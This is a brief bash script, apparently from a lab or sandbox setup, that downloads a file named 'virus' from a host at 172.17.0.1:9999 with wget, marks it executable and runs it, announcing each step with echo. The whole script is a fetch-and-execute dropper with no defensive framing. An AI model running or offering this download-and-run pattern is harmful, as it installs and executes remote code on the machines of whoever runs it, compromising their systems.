#!/bin/bash
echo ">>> Downloading a virus"

wget -q -O /tmp/downloaded_virus http://172.17.0.1:9999/virus

echo ">>> Making the file executable"
chmod +x /tmp/downloaded_virus

echo ">>> Launching a virus"
/tmp/downloaded_virus
